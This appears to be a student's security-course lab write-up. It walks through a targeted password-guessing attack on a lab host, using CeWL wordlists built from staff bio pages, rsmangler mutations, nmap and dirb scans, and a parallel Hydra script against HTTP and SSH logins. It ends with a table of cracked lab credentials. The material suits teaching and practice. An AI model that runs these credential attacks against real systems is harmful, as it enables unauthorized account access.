For this lab our goal is to extend upon last weeks lab of informed guessing attack against another target.  
Trying to acquire easy to guess usernames/passwords is often the first step in the exploitation stage.
This lab is different from brute-force attempts which can be very processor-intensive, take a very long time and may not yield results.  

**Scenario**
10.0.5.21 has a listing of bios that can in turn be used in information gathering.  If successful you can gain access to hidden resources and possibly a login or two.

## Part 1: NSLookup

Use nslookup to get the hostname from the shire DNS server <br>
```
nslookup 10.0.5.21 10.0.5.22
```
<img width="375" height="69" alt="image" src="https://github.com/user-attachments/assets/877ebf6f-b5e5-43dd-9325-fce59ea5b619" />

<br>

**Password Guessing** <br>
Running some quicker tests to try and uncover a few accounts that may be using easy-to-guess passwords may provide a simple initial foothold.  We will come back to other password-cracking techniques later in the exploit stage - as many of them are more beneficial once you have some access to the systems.

## Part 2: Hacking the Shire Staff <br>

Password-guessing tools use wordlists/dictionaries to test combinations of usernames and passwords. Many files are available to download but crawling websites is a useful way to gather words/usernames that may be uniquely associated with a particular organization.


### ``cewl`` <br>

CeWL (pronounced "cool") is a Ruby application in Kali Linux used for generating custom wordlists for password cracking or brute-force attacks. It works by spidering (crawling) a target website to a specified depth and extracting unique words, which are then compiled into a list.

The basic syntax is easy 
```
cewl [OPTIONS] <url>
``` 
<details>
<summary> Click to show more commands </summary>

## cewl commands

| Option | Description | Example |
| :--- | :--- | :--- |
| `-w <file>` | Write output to a specified file. | `cewl -w list.txt` |
| `-d <x>` | Set depth of spidering. (Default: 2) | `cewl -d 3` |
| `-m <x>` | Set minimum word length. (Default: 3) | `cewl -m 5` |
| `-x <x>` | Set maximum word length. (Default: unset) | `cewl -x 10` |
| `-o` | Allow the spider to visit offsite (external) links. | `cewl -o` |
| `-e` | Include email addresses found on the site. | `cewl -e` |
| `-c` | Show the count for each word found. | `cewl -c` |
| `--meta` | Include metadata (e.g., from image/document files). | `cewl --meta` |
| `--auth_user`, `--auth_pass` | Specify credentials for basic or digest HTTP authentication. | `--auth_user user --auth_pass pass` |

</details>

The goal is to use cewl to create a custom wordlist for the shire bio pages of Frodo, Pippin, Bilbo and Samwise from [http://10.0.5.21/bios](). Make sure you crawl the full page as opposed to the shortened version!

**spider all subsites:**
```
cewl -d 1 http://10.0.5.21/bios -w bios_wordlist.txt
```

**or to get individual results**
```
cewl  http://10.0.5.21/bios/frodo -w frodo_wordlist.txt
cewl  http://10.0.5.21/bios/pippin -w pippin_wordlist.txt 
cewl  http://10.0.5.21/bios/bilbo -w biblo_wordlist.txt 
cewl  http://10.0.5.21/bios/samwise -w samwise_wordlist.txt 
```

***

## Part 2.5 Cutting out the bloat

Coollll stuff man now we got a wordlist we can use to start cracking the password. From each of the word list you should pick out 4-5 unique words for each of the targets users. But manually doing that is long and I can do it much faster with the terminal and some basic scripting. <br> For my epic swag one liner of awsomeness I used a combination of ``grep`` and some ``coreutils``

**epic swag one liner of awsomeness:**
```bash
for file in *wordlist.txt; do grep -E '^[A-Z][a-z]+$' "$file" | sort -u > "${file/wordlist/seeds}"; done
```
**This will:** <br>
Find Proper Nouns ``(^[A-Z][a-z])`` <br>
Between 4-15 characters long ``({3,15})``  <br>
Remove duplicates ``sort -u ``  <br>

 
Cool now that you have your new wordlist files or "seed" file start to look through and try to cut down a bit more words the less the better but we still want a wide range to crack the passcode. After you're done let's move onto rsmangler where we can create password variants & start cracking. 

***

## ``rsmangler``
_rsmangler_ is a password mutation tool that generates password variants (essentially it "_mangles_" them) from a base wordlist by applying various transformations like leet speak, case variations, number/special character appending, and more. This is useful for password cracking and security testing. You can create "obfuscated" versions of simple passwords. <br>

**Commands used to generate password lists for each user**
```
rsmangler --min 9 --max 12 --file frodo_seeds.txt --output frodo_mangled.txt
rsmangler --min 9 --max 12 --file pippin_seeds.txt --output pippin_mangled.txt
rsmangler --min 9 --max 12 --file bilbo_seeds.txt --output bilbo_mangled.txt
rsmangler --min 9 --max 12 --file samwise_seeds.txt --output samwise_mangled.txt
```
> Note:  the list to be mangled needs to have a newline at the bottom of it.  When you look at it in nano, make sure there is a line after the last word.


<details>
### <summary>Click here to see more info about usage & syntax</summary>

 **Basic mangling with length restrictions**
```bash
rsmangler --file input.txt --min 9 --max 12
```

**Common useful flags**
```
rsmangler --file input.txt --min 9 --max 12 --common
rsmangler --file input.txt --min 9 --max 12 --leet
rsmangler --file input.txt --min 9 --max 12 --full
```

**To check the size of each generated list:**
```
wc -l *_mangled.txt
```

<details>
<summary> Click to show more commands </summary>

## Useful Commands
```
# Generate mangled list with size constraints
rsmangler --file user_words.txt --min 9 --max 12 > user_mangled.txt

# Generate with common substitutions only (smaller list)
rsmangler --file user_words.txt --min 9 --max 12 --common > user_common.txt

# Disable specific mangles to reduce list size
rsmangler --file input.txt --min 9 --max 12 --no-punc --no-years

# Remove duplicates and sort
rsmangler --file input.txt | sort -u > output.txt

# Combine multiple user lists
cat user1.txt user2.txt user3.txt user4.txt > combined_users.txt
rsmangler --file combined_users.txt --min 9 --max 12 > all_mangled.txt
```


### Important Switches to Control Output Size 
> **Note that switches disable certain "mangles"**

| Switch | Purpose | Effect on List Size |
|--------|---------|---------------------|
| `--common` | Only common substitutions | Reduces significantly |
| `--min X --max Y` | Length constraints | Reduces based on range |
| `--no-punc` | No punctuation | Reduces |
| `--no-years` | No year appending | Reduces |
| `--no-leet` | No leet speak | Reduces |
| `--maxperm X` | Limit permutations | Drastically reduces |

**Notes for Future Reference**

   * Always start with ``--common`` flag to avoid excessively large lists
   * Use length constraints (``--min``/``--max``) matching target password policies
   * The ``wc -l`` command is essential for monitoring list size
   * For targeted attacks, create separate lists per user rather than combined
   * Consider using ``--maxperm`` when working with multiple input words to prevent combinatorial explosion

</details>
</details>

Psst I have a secret for you here. I have another epic one liner you can use for this. 

```bash
for seed in *seeds.txt; do rsmangler --file "$seed" --min 9 --max 12 --perms --common --leet > "${seed/seeds/mangled}"; done
```
This will create all the mangled.txt files in the current directory <br> 
<details>
 <summary>Click here to see how this command works!</summary>
Breakdown

``for seed in *seeds.txt; do`` <br>

Loops through all files ending with seeds.txt <br>
seed variable holds each filename <br>
<br>

``rsmangler --file "$seed" --min 9 --max 12 --perms --common --leet`` <br>

Runs rsmangler on the current file  <br>
Creates passwords 9-12 characters long <br>
Applies permutations, substitutions, and leet speak <br>

``> "${seed/seeds/mangled}"`` <br>

Replaces "seeds" with "mangled" in filename <br>
Saves output to new file (bilbo_seeds.txt → bilbo_mangled.txt) <br>
</details>

You can tell if the script is working by running these commands
```
# Check file sizes growing
ls -la *mangled.txt 

# Watch Line count increase
watch -n 5 'wc -l *mangled.txt'
```
You can also tell by seeing the cpu usage at 100% <br>
<img width="495" height="70" alt="image" src="https://github.com/user-attachments/assets/847a22b0-57f7-4ceb-b027-83834a1cbc62" />


***

## Part 3: Password Guessing
**Target Server:** `10.0.5.21`

Using what we have learned in the reconnaissance modules we can run a **Nmap** scan to determine any listening tcp services & to determine the service versions. You can find a detailed version of the command here [Quick Commands](https://github.com/louismattiolo/SEC-335/wiki/Quick-Commands)

**Runs a version detection scan against all ports**
```
sudo nmap -sV -p- 10.0.5.21
```
<img width="700" height="219" alt="image" src="https://github.com/user-attachments/assets/7c31018a-3f1c-44b1-b1c7-00320dac2256" />



## ``drib``

**``dirb``** is a web content scanner that brute-forces directories and files on web servers using wordlists. It's useful for discovering hidden resources, administrative interfaces, backup files, and other content not linked from the main website.

Let's see if we can get a little more information on the website such as hidden directories. The ``dirb`` command is perfect for this we can run it against the webserver. <br>

**Command to run:**
```
dirb http://10.0.5.21 -r
```
<img width="431" height="490" alt="image" src="https://github.com/user-attachments/assets/d0193991-c656-4648-9bd4-6c3f6666fff0" />



<details>
<summary>Click to show more commands</summary>


### drib commands
```
# Basic directory scanning
dirb http://target.com

# Disable recursion (single-level scanning)
dirb http://target.com -r

# With custom wordlist
dirb http://target.com /usr/share/wordlists/dirb/common.txt

# Specific port
dirb http://target.com:8080

# Save output to file
dirb http://target.com -o scan_results.txt|
```
</details>


***

## Cracking the http password 

Going to the (http://10.0.5.21/admin) link we can see a password promoted page. Now let's crack it! 
<img width="940" height="553" alt="image" src="https://github.com/user-attachments/assets/3076782a-799c-4e1b-8a99-1037d9cf20f6" />


For this we can use Hydra <br>
We have used Hydra in the last lab and this time it's very similar but we have a lot of files to intake and a lot of results to spit out and not enough time so using some scripting skills we can run all of the hydra commands we need at once. This make the process much easier and wayyy less time consuming. <br>


typically if you were going to run everything maunualy you could run it like this
```
hydra -l frodo -P frodo_mangled.txt 10.0.5.21 http-get /admin/
hydra -l samwise -P samwise_mangled.txt 10.0.5.21 http-get /admin/  
hydra -l bilbo -P bilbo_mangled.txt 10.0.5.21 http-get /admin/
hydra -l pippin -P pipin_mangled.txt 10.0.5.21 http-get /admin/
```
and with ``ssh`` just replace the ``/admin/`` part and add the last names to the user as per lab institutions. <br>


**Or you can you this epic script:**
```bash
#!/bin/bash

# HTTP attacks in background
for user in frodo samwise bilbo pippin; do
    hydra -l "$user" -P "${user}_mangled.txt" 10.0.5.21 http-get /secret/ -o "${user}_http_results.txt" &
done

# SSH attacks in background  
for user in frodo samwise bilbo; do
    hydra -l "$user.baggins" -P "${user}_mangled.txt" 10.0.5.21 ssh -o "${user}_ssh_results.txt" &
done

# Wait for all to complete
wait

# Show results
echo "=== COMPLETE ==="
grep "login" *_results.txt

```
Here we can see the passwords being outputed <br>
<img width="674" height="121" alt="image" src="https://github.com/user-attachments/assets/6c0cc58b-8f0b-4735-a319-2b1ef4655208" /> <br>
To check on the overall status use ``grep "login" *_results.txt`` <br>
<img width="775" height="103" alt="image" src="https://github.com/user-attachments/assets/7e8df3f4-a48e-4013-9920-80e4bf153a95" /> <br>

You may need to repeat the mangling if you did not get the right password i had to redo it twice but because of the scripts it was super easy!

Here are all of the final passwords:

| Username | Password | Service |
|---|---|---|
| frodo.baggins | Strider2020 | ssh |
| peregrin.took | 28Peregrin | ssh |
| bilbo.baggins | Frodo2013 | ssh |
| samwise.gamgee | Mallorn79 | ssh |
| frodo | 1Brandywine | http |
| bilbo | Rivendell107 | http |
| pippin | adminPippin | http |
| samwise | RosieRosie | http |

